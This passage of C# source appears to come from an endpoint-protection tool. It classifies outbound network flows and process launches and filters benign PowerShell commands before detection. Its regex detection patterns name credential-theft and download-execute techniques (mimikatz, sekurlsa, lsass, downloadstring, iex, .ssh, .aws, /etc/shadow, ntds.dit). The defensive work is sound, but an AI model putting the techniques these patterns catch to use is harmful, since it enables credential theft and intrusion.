            path.StartsWith("/bin/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/sbin/", StringComparison.OrdinalIgnoreCase))
        {
            return false;
        }

        if (path.Contains(@"\AppData\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\ProgramData\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/AppData/", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/ProgramData/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/home/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/Users/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("~/", StringComparison.Ordinal))
        {
            return true;
        }

        var userProfile = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        if (!string.IsNullOrWhiteSpace(userProfile) &&
            path.StartsWith(userProfile.TrimEnd('\\', '/') + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase))
        {
            return true;
        }

        return false;
    }

    internal static bool NeedsSignatureVerification(string normalizedApp, string? appPath)
    {
        if (string.IsNullOrWhiteSpace(appPath) || LolbinProcessNames.Contains(normalizedApp))
        {
            return false;
        }

        if (!OperatingSystem.IsWindows() && !OperatingSystem.IsMacOS() &&
            SignatureVerifierForTests is null && AsyncSignatureVerifierForTests is null)
        {
            return false;
        }

        return IsTempOrDownloadsStagingPath(appPath) || IsUserWritableAppPath(appPath);
    }

    internal static NormalizedBehaviorEvent BuildObservedNetworkFlowEvent(
        string appName,
        string appPath,
        string host,
        int port,
        bool isLocalOrPrivate,
        bool? knownSignatureValid = null)
    {
        var normalizedApp = NormalizeProcessFamily(appName);
        var isIpLiteral = IPAddress.TryParse(host, out _);
        var isTempOrDownloads = IsTempOrDownloadsStagingPath(appPath);
        var isUserWritablePath = IsUserWritableAppPath(appPath);
        var isRecognizedUserInstallRoot = IsRecognizedUserInstallRoot(appPath);
        var isSystemDir = IsSystemDirectoryPath(appPath);

        var isLolbin = LolbinProcessNames.Contains(normalizedApp);
        var isLoopbackDest = (IPAddress.TryParse(host, out var parsedHostIp) &&
                              IPAddress.IsLoopback(parsedHostIp.IsIPv4MappedToIPv6 ? parsedHostIp.MapToIPv4() : parsedHostIp)) ||
                             string.Equals(host, "localhost", StringComparison.OrdinalIgnoreCase);
        var isLanExemptDevPort = (port == 9222 || port == 9001) && isLocalOrPrivate;
        var isHighRiskC2Port = HighRiskC2Ports.Contains(port) && !isLoopbackDest && !isLanExemptDevPort;
        var hasValidSignature = (isTempOrDownloads || isUserWritablePath) && !isLolbin &&
            (knownSignatureValid ?? HasTrustedAuthenticodeSignature(appPath));
        var explicitlyUnsigned = knownSignatureValid == false ||
            (SignatureVerifierForTests is not null && !hasValidSignature);
        var isProtectedInfraDomain = !string.IsNullOrWhiteSpace(host) &&
            LocalThreatHeuristics.IsProtectedInfrastructureIndicator(host);
        var isCalmProtectedCliFetch =
            (string.Equals(normalizedApp, "curl", StringComparison.OrdinalIgnoreCase) ||
             string.Equals(normalizedApp, "wget", StringComparison.OrdinalIgnoreCase)) &&
            isProtectedInfraDomain &&
            (port == 80 || port == 443);

        string parentClass;
        bool isSigned;
        bool userTrusted;
        bool destIsNew;
        var effectiveIsLolbin = isLolbin && !isCalmProtectedCliFetch;

        if (isTempOrDownloads && !hasValidSignature)
        {
            parentClass = "unknown";
            isSigned = false;
            userTrusted = false;
            destIsNew = true;
        }
        else if (isCalmProtectedCliFetch)
        {
            parentClass = "system";
            isSigned = true;
            userTrusted = true;
            destIsNew = false;
        }
        else if (isLolbin)
        {
            parentClass = "shell";
            isSigned = true;
            userTrusted = false;
            destIsNew = true;
        }
        else if (BrowserProcessNames.Contains(normalizedApp) &&
                 (!isUserWritablePath || hasValidSignature || (isRecognizedUserInstallRoot && !isHighRiskC2Port && !explicitlyUnsigned)))
        {
            parentClass = "browser";
            isSigned = true;
            userTrusted = true;
            destIsNew = isHighRiskC2Port;
        }
        else if (TrustedP2pAndMediaProcessNames.Contains(normalizedApp) &&
                 (!isUserWritablePath || hasValidSignature || (isRecognizedUserInstallRoot && !isHighRiskC2Port && !explicitlyUnsigned)))
        {
            parentClass = "system";
            isSigned = true;
            userTrusted = true;
            destIsNew = false;
        }
        else if ((AiAgentProcessNames.Contains(normalizedApp) &&
                  (!isUserWritablePath || hasValidSignature || (isRecognizedUserInstallRoot && port == 443 && !isHighRiskC2Port && !explicitlyUnsigned))) ||
                 (!isTempOrDownloads && IsInstalledUserSpaceAiRoot(appPath) && port == 443 && !isHighRiskC2Port && !explicitlyUnsigned))
        {
            parentClass = "ai_agent";
            isSigned = true;
            userTrusted = true;
            destIsNew = isHighRiskC2Port;
        }
        else if ((IdeAndDevProcessNames.Contains(normalizedApp) &&
                  (!isUserWritablePath || hasValidSignature || (isRecognizedUserInstallRoot && port == 443 && !isHighRiskC2Port && !explicitlyUnsigned))) ||
                 (!isTempOrDownloads && IsInstalledUserSpaceIdeRoot(appPath) && port == 443 && !isHighRiskC2Port && !explicitlyUnsigned))
        {
            parentClass = "ide";
            isSigned = true;
            userTrusted = true;
            destIsNew = isHighRiskC2Port;
        }
        else if (isUserWritablePath && !hasValidSignature &&
                 !(isRecognizedUserInstallRoot && !isHighRiskC2Port && !explicitlyUnsigned))
        {
            // Never fabricate isSigned=true / parentClass="system" / userTrusted=true for
            // unsigned binaries residing in %APPDATA%, %LOCALAPPDATA%, ProgramData, or $HOME.
            parentClass = "unknown";
            isSigned = false;
            userTrusted = false;
            destIsNew = true;
        }
        else if (isHighRiskC2Port)
        {
            // Never force isSigned=false solely by destination port.
            parentClass = "system";
            isSigned = true;
            userTrusted = false;
            destIsNew = true;
        }
        else
        {
            // Regular installed OS, enterprise, comms, gaming, or Authenticode-signed updater applications.
            parentClass = "system";
            isSigned = true;
            userTrusted = true;
            destIsNew = false;
        }

        var signatureChecked = isSystemDir ||
            knownSignatureValid.HasValue ||
            ((isTempOrDownloads || isUserWritablePath) && !isLolbin &&
             (OperatingSystem.IsWindows() || OperatingSystem.IsMacOS() || SignatureVerifierForTests is not null));

        return new NormalizedBehaviorEvent(
            EntityId: $"net:{normalizedApp}",
            Surface: "network_flow",
            AppFamily: normalizedApp,
            ParentClass: parentClass,
            Text: $"outbound {normalizedApp} -> {host}:{port}",
            IsSignedBinary: isSigned,
            IsSystemDir: isSystemDir,
            IsTempOrDownloads: isTempOrDownloads && !hasValidSignature,
            IsLolbin: effectiveIsLolbin,
            DestIsPublic: !isLocalOrPrivate,
            DestIsNewEndpoint: destIsNew,
            DestPort: port,
            Domain: isIpLiteral ? string.Empty : host,
            IsProtectedInfraDomain: isProtectedInfraDomain,
            UserTrustedApp: userTrusted,
            SignatureChecked: signatureChecked);
    }

    /// <summary>
    /// Feeds live watched LOLBin / script process command lines from Command Guard into LockTier
    /// Neural's <c>process_spawn</c> surface (non-blocking bounded queue, 10-minute dedupe, no-op when OFF).
    /// </summary>
    public void ObserveProcessSpawn(string processName, int processId, string? appPath, string commandLine)
    {
        if (_disposed || !NeuralEnabled || (!EndpointNetEnabled && !IsMdmEnforced) || !_client.IsRunning || string.IsNullOrWhiteSpace(commandLine))
        {
            return;
        }

        if (LockTier.Core.Protection.ProtectedProcesses.IsOwnLockTierBinary(appPath, processId))
        {
            return;
        }

        var trimmedCmd = commandLine.Trim();
        if (trimmedCmd.Length < 12)
        {
            return;
        }

        var normalizedApp = NormalizeProcessFamily(SanitizeObservedLabel(processName, 128));
        if (normalizedApp.Length == 0)
        {
            normalizedApp = "unknown";
        }

        if (IsBenignTelemetryProcessSpawn(normalizedApp, trimmedCmd))
        {
            return;
        }

        if (IsAllowedScriptBySha256(trimmedCmd))
        {
            return;
        }

        var now = DateTimeOffset.UtcNow;
        var key = $"proc:{normalizedApp}:{trimmedCmd.GetHashCode(StringComparison.OrdinalIgnoreCase):x8}";
        if (_observedFlows.TryGetValue(key, out var until) && until > now)
        {
            return;
        }

        _observedFlows[key] = now.AddMinutes(10);
        if (_observedFlows.Count > 512)
        {
            PruneObservedFlows(now);
        }

        var ev = BuildObservedProcessSpawnEvent(processName, processId, appPath, trimmedCmd);
        RecordObservedEntityMetadata(ev.EntityId, appPath, processId, normalizedApp);

        _ = _client.TryEnqueue(ev);
    }

    private static readonly Regex BenignPidusageWmiRegex = new(
        @"^(?:(?:""[^""\r\n]*\\)?(?:powershell|pwsh)(?:\.exe)?""?\s+)?(?:-(?:NoProfile|NonInteractive)\s+)*-(?:c|Command)\s+(?:gwmi|Get-WmiObject|Get-CimInstance)\s+win32_process\s+-Filter\s+['""]ProcessId=\d+(?:\s+or\s+ProcessId=\d+)*['""]\s*\|\s*(?:select|Select-Object)\s+[A-Za-z0-9_,\s]+(?:\|\s*(?<fmt>[A-Za-z-]+))?\s*$",
        RegexOptions.IgnoreCase | RegexOptions.CultureInvariant | RegexOptions.Compiled,
        TimeSpan.FromMilliseconds(50));

    private static readonly Regex CommandUrlRegex = new(
        @"\bhttps?://[^\s""'<>|;()/`\\]+",
        RegexOptions.IgnoreCase | RegexOptions.CultureInvariant | RegexOptions.Compiled,
        TimeSpan.FromMilliseconds(50));

    private static readonly HashSet<string> ShellPromptInitApps = new(StringComparer.OrdinalIgnoreCase)
    {
        "powershell", "pwsh", "bash", "zsh", "sh",
        "starship", "oh-my-posh", "zoxide", "fnm", "mise", "direnv", "conda",
    };

    private static readonly Regex BenignLocalShellInitRegex = new(
        @"^(?:(?:""[^""\r\n]*[\\/])?(?:powershell|pwsh|bash|zsh|sh)(?:\.exe)?""?\s+(?:-(?:NoProfile|NonInteractive|NoLogo|l|i)\s+)*(?:-(?:c|Command)\s+)?['""]?)?(?:(?:""[^""\r\n]*[\\/])?(?:starship(?:\.exe)?""?\s+init\s+(?:powershell|pwsh|bash|zsh|fish)|oh-my-posh(?:\.exe)?""?\s+init\s+(?:pwsh|powershell|bash|zsh|fish)|zoxide(?:\.exe)?""?\s+init\s+(?:powershell|pwsh|bash|zsh|fish)|fnm(?:\.exe)?""?\s+env|mise(?:\.exe)?""?\s+activate(?:\s+(?:pwsh|powershell|bash|zsh|fish))?|direnv(?:\.exe)?""?\s+(?:hook|export)\s+(?:pwsh|powershell|bash|zsh|fish|json)|conda(?:\.exe)?""?\s+(?:shell\.[A-Za-z0-9_-]+\s+hook|activate\s+[A-Za-z0-9_.-]+)))(?:\s+(?:--[A-Za-z0-9_-]+(?:[=\s]+[^\s""'`;|&()<>]+)?|-[A-Za-z](?:\s+[^\s""'`;|&()<>]+)?))*['""]?\s*$",
        RegexOptions.IgnoreCase | RegexOptions.CultureInvariant | RegexOptions.Compiled,
        TimeSpan.FromMilliseconds(50));

    private static readonly Regex BenignReadOnlyWebRequestPrefixRegex = new(
        @"^(?:(?:""[^""\r\n]*\\)?(?:powershell|pwsh)(?:\.exe)?""?\s+)?(?:-(?:NoProfile|NonInteractive|NoLogo)\s+)*(?:-(?:c|Command)\s+)?(?:Invoke-WebRequest|Invoke-RestMethod|iwr|irm)\s+",
        RegexOptions.IgnoreCase | RegexOptions.CultureInvariant | RegexOptions.Compiled,
        TimeSpan.FromMilliseconds(50));

    private static readonly Regex UnsafeWebRequestTokensRegex = new(
        @"(?:(?:^|\s)-(?:outf\w*|inf\w*|body\b|enc\w*|encodedcommand\b|method\s+(?!get\b|head\b)[A-Za-z]+)|\b(?:iex|invoke-expression|start-process|saps|set-alias|sal)\b)",
        RegexOptions.IgnoreCase | RegexOptions.CultureInvariant | RegexOptions.Compiled,
        TimeSpan.FromMilliseconds(50));

    /// <summary>
    /// Returns true only when <paramref name="commandLine"/> contains at least one valid HTTPS URL,
    /// no plain HTTP URL, no userinfo spoofing, and every URL host resolves to a known protected
    /// infrastructure domain in <see cref="LocalThreatHeuristics"/>.
    /// </summary>
    internal static bool HasOnlyProtectedHttpsUrls(string? commandLine)
    {
        if (string.IsNullOrWhiteSpace(commandLine) ||
            !commandLine.Contains("://", StringComparison.Ordinal))
        {
            return false;
        }

        try
        {
            var foundAny = false;
            foreach (Match match in CommandUrlRegex.Matches(commandLine))
            {
                var rawUrl = match.Value.TrimEnd('.', ',', ':', ')', ']', '}');
                if (!Uri.TryCreate(rawUrl, UriKind.Absolute, out var uri) ||
                    !string.Equals(uri.Scheme, Uri.UriSchemeHttps, StringComparison.OrdinalIgnoreCase) ||
                    !string.IsNullOrEmpty(uri.UserInfo) ||
                    string.IsNullOrWhiteSpace(uri.DnsSafeHost))
                {
                    return false;
                }

                if (!LocalThreatHeuristics.IsProtectedInfrastructureIndicator(uri.DnsSafeHost))
                {
                    return false;
                }

                foundAny = true;
            }

            return foundAny;
        }
        catch (RegexMatchTimeoutException)
        {
            return false;
        }
    }

    /// <summary>
    /// Filters strictly known benign read-only process telemetry probes (such as Node.js
    /// <c>pidusage</c> querying <c>win32_process</c> CPU/RAM stats by PID), local shell prompt/env
    /// initializers with no URL or chaining, and read-only <c>Invoke-WebRequest</c>/<c>Invoke-RestMethod</c>
    /// calls to known protected infrastructure domains before forwarding to <c>locktier-neurald</c>.
    /// Any shell metacharacter or command chaining fails closed.
    /// </summary>
    internal static string NormalizeUnicodeDashes(string input)
    {
        if (string.IsNullOrEmpty(input))
        {
            return input;
        }

        if (input.IndexOfAny(['\u2010', '\u2011', '\u2012', '\u2013', '\u2014', '\u2015', '\u2212']) < 0)
        {
            return input;
        }

        return input
            .Replace('\u2010', '-')
            .Replace('\u2011', '-')
            .Replace('\u2012', '-')
            .Replace('\u2013', '-')
            .Replace('\u2014', '-')
            .Replace('\u2015', '-')
            .Replace('\u2212', '-');
    }

    private static readonly Regex BenignReadOnlyDevPowerShellRegex = new(
        @"^(?:(?:""[^""\r\n]*[\\/])?(?:powershell|pwsh)(?:\.exe)?""?\s+)?(?:-(?:NoProfile|NonInteractive|NoLogo|ExecutionPolicy\s+RemoteSigned)\s+)*(?:-(?:c|Command)\s+)?['""]?(?:Get-ChildItem|Get-Content|Select-String|Get-Date|Get-Location|Test-Path|Get-Item|Get-Process|Get-Service|Resolve-Path|Split-Path|Join-Path|Write-Output|git\s+(?:status|log|diff|rev-parse|branch|show|config\s+--get)|dotnet\s+(?:--info|--version|--list-sdks|build|test)|npm\s+(?:--version|ls)|node\s+(?:-v|--version)|python3?\s+(?:--version|-V))\b",
        RegexOptions.IgnoreCase | RegexOptions.CultureInvariant | RegexOptions.Compiled,
        TimeSpan.FromMilliseconds(250));

    private static readonly Regex DangerousPowerShellSignalRegex = new(
        @"(?:(?:^|\s)-(?:enc\w*|encodedcommand|e\s+[A-Za-z0-9+/=]{16,})|\b(?:iex|invoke-expression|invoke-command|icm|out-file|set-content|add-content|set-clipboard|stop-process|downloadstring|downloadfile|webclient|frombase64string|start-process|lsass|sekurlsa|mimikatz|get-credential|cmdkey|dpapi|vaultcmd|keychain)\b|(?:^|[\s""'\\/])\.(?:ssh|aws|env|gnupg|kube|netrc|git-credentials)\b|(?:\\sam|/sam|/etc/shadow)\b|login\s+data|ntds\.dit|web\s+data)",
        RegexOptions.IgnoreCase | RegexOptions.CultureInvariant | RegexOptions.Compiled,
        TimeSpan.FromMilliseconds(250));

    internal static bool IsBenignReadOnlyDevPowerShell(string commandLine)
    {
        if (string.IsNullOrWhiteSpace(commandLine))
        {
            return false;
        }

        try
        {
            var trimmed = NormalizeUnicodeDashes(commandLine.Trim());
            if (trimmed.IndexOfAny(['|', '{', '}']) >= 0)
            {
                return false;
            }

            if (DangerousPowerShellSignalRegex.IsMatch(trimmed))
            {
                return false;
            }

            if (trimmed.Contains("http://", StringComparison.OrdinalIgnoreCase) ||
                (trimmed.Contains("https://", StringComparison.OrdinalIgnoreCase) && !HasOnlyProtectedHttpsUrls(trimmed)))
            {
                return false;
            }

            return BenignReadOnlyDevPowerShellRegex.IsMatch(trimmed);
        }
        catch (RegexMatchTimeoutException)
        {
            return false;
        }
    }

    internal static bool IsBenignTelemetryProcessSpawn(string normalizedApp, string commandLine)
    {
        if (string.IsNullOrWhiteSpace(commandLine))
        {
            return false;
        }

        var trimmed = NormalizeUnicodeDashes(commandLine.Trim());
        if (trimmed.IndexOfAny([';', '&', '`', '$', '(', ')', '<', '>', '\r', '\n']) >= 0)
        {
            return false;
        }

        var isPowerShell =
            string.Equals(normalizedApp, "powershell", StringComparison.OrdinalIgnoreCase) ||
            string.Equals(normalizedApp, "pwsh", StringComparison.OrdinalIgnoreCase);

        try
        {
            if (isPowerShell)
            {
                if (IsBenignReadOnlyDevPowerShell(trimmed))
                {
                    return true;
                }

                var match = BenignPidusageWmiRegex.Match(trimmed);
                if (match.Success)
                {
                    var fmtGroup = match.Groups["fmt"];
                    if (!fmtGroup.Success || string.IsNullOrEmpty(fmtGroup.Value))
                    {
                        return true;
                    }

                    var fmt = fmtGroup.Value;
                    return "format-list".StartsWith(fmt, StringComparison.OrdinalIgnoreCase) ||
                        "format-table".StartsWith(fmt, StringComparison.OrdinalIgnoreCase) ||
                        string.Equals(fmt, "fl", StringComparison.OrdinalIgnoreCase) ||
                        string.Equals(fmt, "ft", StringComparison.OrdinalIgnoreCase);
                }

                // Read-only Invoke-WebRequest / Invoke-RestMethod to known protected domains without
                // piping, IEX, -OutFile, or mutating HTTP methods.
                if (trimmed.IndexOf('|') < 0 &&
                    BenignReadOnlyWebRequestPrefixRegex.IsMatch(trimmed) &&
                    !UnsafeWebRequestTokensRegex.IsMatch(trimmed) &&
                    HasOnlyProtectedHttpsUrls(trimmed))
                {
                    return true;
                }
            }

            // Strictly benign local shell prompt / env init commands with NO URL and NO piping/chaining.
            if (ShellPromptInitApps.Contains(normalizedApp) &&
                trimmed.IndexOf('|') < 0 &&
                !trimmed.Contains("://", StringComparison.Ordinal) &&
                !trimmed.Contains(@"\\", StringComparison.Ordinal) &&
                !UnsafeWebRequestTokensRegex.IsMatch(trimmed) &&
                BenignLocalShellInitRegex.IsMatch(trimmed))
            {
                return true;
            }

            return false;
        }
        catch (RegexMatchTimeoutException)
        {
            return false;
        }
    }

    internal static NormalizedBehaviorEvent BuildObservedProcessSpawnEvent(
        string processName,
        int processId,
        string? appPath,
        string commandLine)
    {
        var normalizedApp = NormalizeProcessFamily(SanitizeObservedLabel(processName, 128));
        if (normalizedApp.Length == 0)
        {
            normalizedApp = "unknown";
        }

        var path = (appPath ?? string.Empty).Trim();
        var isTempOrDownloads = IsTempOrDownloadsStagingPath(path);
        var isUserWritablePath = IsUserWritableAppPath(path);
        var isSystemDir = IsSystemDirectoryPath(path);

        var isLolbin = LolbinProcessNames.Contains(normalizedApp);
        var hasValidSignature = (isTempOrDownloads || isUserWritablePath) && !isLolbin && HasTrustedAuthenticodeSignature(path);
        var signatureChecked = isSystemDir ||
            ((isTempOrDownloads || isUserWritablePath) && !isLolbin &&
             (OperatingSystem.IsWindows() || OperatingSystem.IsMacOS() || SignatureVerifierForTests is not null));
        var isSigned = isSystemDir || (!isTempOrDownloads && !isUserWritablePath) || hasValidSignature;
        var isProtectedInfraDomain = HasOnlyProtectedHttpsUrls(commandLine);
        var snippet = commandLine.Trim();

        return new NormalizedBehaviorEvent(
            EntityId: processId > 0 ? $"proc:{normalizedApp}:{processId}" : $"proc:{normalizedApp}",
            Surface: "process_spawn",
            AppFamily: normalizedApp,
            ParentClass: isLolbin ? "shell" : (isSigned ? "system" : "unknown"),
            Text: snippet,
            IsSignedBinary: isSigned,
            IsSystemDir: isSystemDir,
            IsTempOrDownloads: isTempOrDownloads && !hasValidSignature,
            IsLolbin: isLolbin,
            IsProtectedInfraDomain: isProtectedInfraDomain,
            UserTrustedApp: !isLolbin && isSigned && !isTempOrDownloads,
            SignatureChecked: signatureChecked);
    }

    internal static bool TryGetCachedAuthenticodeSignature(string? filePath, out bool isSigned)
    {
        isSigned = false;
        if (string.IsNullOrWhiteSpace(filePath))
        {
            return true;
        }

        if (SignatureVerifierForTests is not null)
        {
            isSigned = SignatureVerifierForTests(filePath);
            return true;
        }

        var trimmed = filePath.Trim();
        if (AsyncSignatureVerifierForTests is not null)
        {
            var asyncKey = $"async-test|{trimmed}";
            return AuthenticodeCache.TryGetValue(asyncKey, out isSigned);
        }

        if (!OperatingSystem.IsWindows() && !OperatingSystem.IsMacOS())
        {
            return true;
        }

        if (!TryBuildAuthenticodeCacheKey(trimmed, out var cacheKey, out _))
        {
            return true;
        }

        return AuthenticodeCache.TryGetValue(cacheKey, out isSigned);
    }

    private static bool TryBuildAuthenticodeCacheKey(string trimmed, out string cacheKey, out bool isMacBundle)
    {
        cacheKey = string.Empty;
        isMacBundle = false;
        try
        {
            var fileInfo = new FileInfo(trimmed);
            if (fileInfo.Exists)
            {
                cacheKey = $"{trimmed}|{fileInfo.Length}|{fileInfo.LastWriteTimeUtc.Ticks}";
                return true;
            }

            if (OperatingSystem.IsMacOS() &&
                trimmed.EndsWith(".app", StringComparison.OrdinalIgnoreCase) &&
                Directory.Exists(trimmed))
            {
                isMacBundle = true;
                var dirInfo = new DirectoryInfo(trimmed);
                cacheKey = $"{trimmed}|dir|{dirInfo.LastWriteTimeUtc.Ticks}";
                return true;
            }
        }
        catch
        {
        }

        return false;
    }

    private static void CacheAuthenticodeResult(string cacheKey, bool verified)
    {
        if (AuthenticodeCache.Count >= 512)
        {
            AuthenticodeCache.Clear();
        }

        AuthenticodeCache[cacheKey] = verified;
    }

    private static async Task<bool> RunAndCacheAsync(string cacheKey, Func<Task<bool>> verifyAsync)
    {
        try
        {
            var verified = await verifyAsync().ConfigureAwait(false);
            CacheAuthenticodeResult(cacheKey, verified);
            return verified;
        }
        catch
        {
            CacheAuthenticodeResult(cacheKey, false);
            return false;
        }
        finally
        {
            AuthenticodeInFlight.TryRemove(cacheKey, out _);
        }
    }

    private static bool RunAndCacheSync(string cacheKey, string trimmedPath, bool isMacBundle)
    {
        try
        {
            var verified = false;
            if (File.Exists(trimmedPath) || (isMacBundle && Directory.Exists(trimmedPath)))
            {
                verified = LocalThreatHeuristics.HasTrustedAuthenticodeSignature(trimmedPath);
            }

            CacheAuthenticodeResult(cacheKey, verified);
            return verified;
        }
        catch
        {
            CacheAuthenticodeResult(cacheKey, false);
            return false;
        }
        finally
        {
            AuthenticodeInFlight.TryRemove(cacheKey, out _);
        }
    }

    internal static async Task<bool> VerifyAndCacheAuthenticodeSignatureAsync(string? filePath)
    {
        if (string.IsNullOrWhiteSpace(filePath))
        {
            return false;
        }

        var trimmed = filePath.Trim();
        if (AsyncSignatureVerifierForTests is { } asyncVerifier)
        {
            var asyncKey = $"async-test|{trimmed}";
            if (AuthenticodeCache.TryGetValue(asyncKey, out var cachedAsync))
            {
                return cachedAsync;
            }

            var lazyAsync = AuthenticodeInFlight.GetOrAdd(
                asyncKey,
                _ => new Lazy<Task<bool>>(
                    () => RunAndCacheAsync(asyncKey, () => asyncVerifier(trimmed)),
                    LazyThreadSafetyMode.ExecutionAndPublication));
            return await lazyAsync.Value.ConfigureAwait(false);
        }

        if (!OperatingSystem.IsWindows() && !OperatingSystem.IsMacOS())
        {
            return false;
        }

        if (!TryBuildAuthenticodeCacheKey(trimmed, out var cacheKey, out var isMacBundle))
        {
            return false;
        }

        if (AuthenticodeCache.TryGetValue(cacheKey, out var cached))
        {
            return cached;
        }

        var lazy = AuthenticodeInFlight.GetOrAdd(
            cacheKey,
            _ => new Lazy<Task<bool>>(
                () => Task.Run(() => RunAndCacheSync(cacheKey, trimmed, isMacBundle)),
                LazyThreadSafetyMode.ExecutionAndPublication));
        return await lazy.Value.ConfigureAwait(false);
    }

    internal static bool HasTrustedAuthenticodeSignature(string? filePath)
    {
        if (string.IsNullOrWhiteSpace(filePath))
        {
            return false;
        }

        if (SignatureVerifierForTests is not null)
        {
            return SignatureVerifierForTests(filePath);
        }

        var trimmed = filePath.Trim();
        if (AsyncSignatureVerifierForTests is not null)
        {
            return AuthenticodeCache.TryGetValue($"async-test|{trimmed}", out var cachedAsync) && cachedAsync;
        }

        if (!OperatingSystem.IsWindows() && !OperatingSystem.IsMacOS())
        {
            return false;
        }

        try
        {
            if (!TryBuildAuthenticodeCacheKey(trimmed, out var cacheKey, out var isMacBundle))
            {
                return false;
            }

            if (AuthenticodeCache.TryGetValue(cacheKey, out var cached))
            {
                return cached;
            }

            var lazy = AuthenticodeInFlight.GetOrAdd(
                cacheKey,
                _ => new Lazy<Task<bool>>(
                    () => Task.Run(() => RunAndCacheSync(cacheKey, trimmed, isMacBundle)),
                    LazyThreadSafetyMode.ExecutionAndPublication));
            _ = lazy.Value;
            return false;
        }
        catch
        {
            return false;
        }
    }

    private static string NormalizeProcessFamily(string raw)
    {
        var clean = raw.Trim().ToLowerInvariant();
        if (clean.EndsWith(".exe", StringComparison.Ordinal))
        {
            clean = clean[..^4];
        }
        else if (clean.EndsWith(".app", StringComparison.Ordinal))
        {
            clean = clean[..^4];
        }

        return clean.Length == 0 ? "unknown" : clean;
    }

    private static string SanitizeObservedLabel(string? raw, int maxLen)
    {
        if (string.IsNullOrWhiteSpace(raw))
        {
            return string.Empty;
        }

        var sb = new System.Text.StringBuilder(Math.Min(maxLen, raw.Trim().Length));
        foreach (var ch in raw.Trim())
        {
            if (sb.Length >= maxLen)
            {
                break;
            }

            if (!char.IsControl(ch) && ch is not ('\u2028' or '\u2029'))
            {
                sb.Append(ch);
            }
        }

        return sb.ToString().Trim();
    }

    private static bool TryParseObservedEndpoint(string endpoint, out string host, out int port, out bool isLocalOrPrivate)
    {
        host = string.Empty;
        port = 0;
        isLocalOrPrivate = false;
        if (string.IsNullOrWhiteSpace(endpoint) || endpoint.Length > 256)
        {
            return false;
        }

        var ep = endpoint.Trim();
        string hostPart;
        string? portPart = null;
        if (ep[0] == '[')
        {
            var close = ep.IndexOf(']');
            if (close <= 1)
            {
                return false;
            }

            hostPart = ep[1..close];
            if (close + 1 < ep.Length)
            {
                if (ep[close + 1] != ':')
                {
                    return false;
                }

                portPart = ep[(close + 2)..];
            }
        }
        else
        {
            var firstColon = ep.IndexOf(':');
            var lastColon = ep.LastIndexOf(':');
            if (lastColon > 0 && firstColon == lastColon)
            {
                hostPart = ep[..lastColon];
                portPart = ep[(lastColon + 1)..];
            }
            else
            {
                hostPart = ep;
            }
        }

        if (hostPart.Length == 0 || hostPart.Length > 253)
        {
            return false;
        }

        foreach (var ch in hostPart)
        {
            if (char.IsControl(ch) || char.IsWhiteSpace(ch) || ch is '/' or '\\' or '@' or '?' or '#')
            {
                return false;
            }
        }

        if (portPart is not null)
        {
            if (!int.TryParse(portPart, NumberStyles.None, CultureInfo.InvariantCulture, out port) || port is < 0 or > 65535)
            {
                return false;
            }
        }

        host = hostPart.Trim('[', ']').TrimEnd('.');
        if (host.Length == 0)
        {
            return false;
        }

        if (host.Equals("localhost", StringComparison.OrdinalIgnoreCase) ||
            host.EndsWith(".localhost", StringComparison.OrdinalIgnoreCase) ||
            host.EndsWith(".local", StringComparison.OrdinalIgnoreCase))
        {
            return false;
        }

        if (IPAddress.TryParse(host, out var ip))
        {
            if (IPAddress.IsLoopback(ip) || ip.Equals(IPAddress.Any) || ip.Equals(IPAddress.IPv6Any))
            {
                return false;
            }

            if (ip.IsIPv4MappedToIPv6)
            {
                ip = ip.MapToIPv4();
                host = ip.ToString();
            }

            isLocalOrPrivate = IsPrivateOrLocalAddress(ip);
            return true;
        }

        if (!host.Contains('.') || host.Length > 253)
        {
            return false;
        }

        foreach (var ch in host)
        {
            if (!char.IsLetterOrDigit(ch) && ch is not ('-' or '.' or '_'))
            {
                return false;
            }
        }

        return true;
    }

    private static bool IsPrivateOrLocalAddress(IPAddress ip)
    {
        if (ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
        {
            var b = ip.GetAddressBytes();
            return b[0] == 10 ||
                   (b[0] == 172 && b[1] is >= 16 and <= 31) ||
                   (b[0] == 192 && b[1] == 168) ||
                   (b[0] == 169 && b[1] == 254) ||
                   (b[0] == 100 && b[1] is >= 64 and <= 127) ||
                   b[0] == 0 ||
                   b[0] >= 224;
        }

        if (ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetworkV6)
        {
            var b = ip.GetAddressBytes();
            return ip.IsIPv6LinkLocal || ip.IsIPv6SiteLocal || ip.IsIPv6Multicast || (b[0] & 0xFE) == 0xFC;
        }

        return false;
    }

    private void PruneObservedFlows(DateTimeOffset now)
    {
        if (_observedFlows.IsEmpty)
        {
            return;
        }

        var expiredRemoved = 0;
        foreach (var kv in _observedFlows)
        {
            if (kv.Value <= now)
            {
                if (_observedFlows.TryRemove(kv.Key, out _) && ++expiredRemoved >= 128)
                {
                    break;
                }
            }
        }

        if (_observedFlows.Count >= 512)
        {
            var excess = _observedFlows.Count - 511;
            var toRemove = _observedFlows
                .ToArray()
                .OrderBy(kv => kv.Value)
                .Take(Math.Max(excess, 64))
                .Select(kv => kv.Key);
            foreach (var key in toRemove)
            {
                _observedFlows.TryRemove(key, out _);
            }
        }
    }

    public Func<NeuralFindingRow, string, string>? EnterpriseOcsfFormatter
    {
        get => _enterpriseOcsfFormatter;
        set
        {
            _enterpriseOcsfFormatter = value;
            OnPropertyChanged(nameof(HasEnterpriseOcsf));
        }
    }

    public Func<bool>? EnterpriseOcsfLicenseCheck
    {
        get => _enterpriseOcsfLicenseCheck;
        set
        {
            _enterpriseOcsfLicenseCheck = value;
            OnPropertyChanged(nameof(HasEnterpriseOcsf));
        }
    }

    public bool HasEnterpriseOcsf =>
        _enterpriseOcsfFormatter is not null &&
        (_enterpriseOcsfLicenseCheck?.Invoke() ?? true);

    internal void NotifyLicenseStateChanged()
    {
        OnPropertyChanged(nameof(HasEnterpriseOcsf));
        OnPropertyChanged(nameof(IsMdmEnforced));
        OnPropertyChanged(nameof(CanMarkBenign));
        OnPropertyChanged(nameof(MarkBenignToolTip));
        OnPropertyChanged(nameof(MdmStatusText));
    }

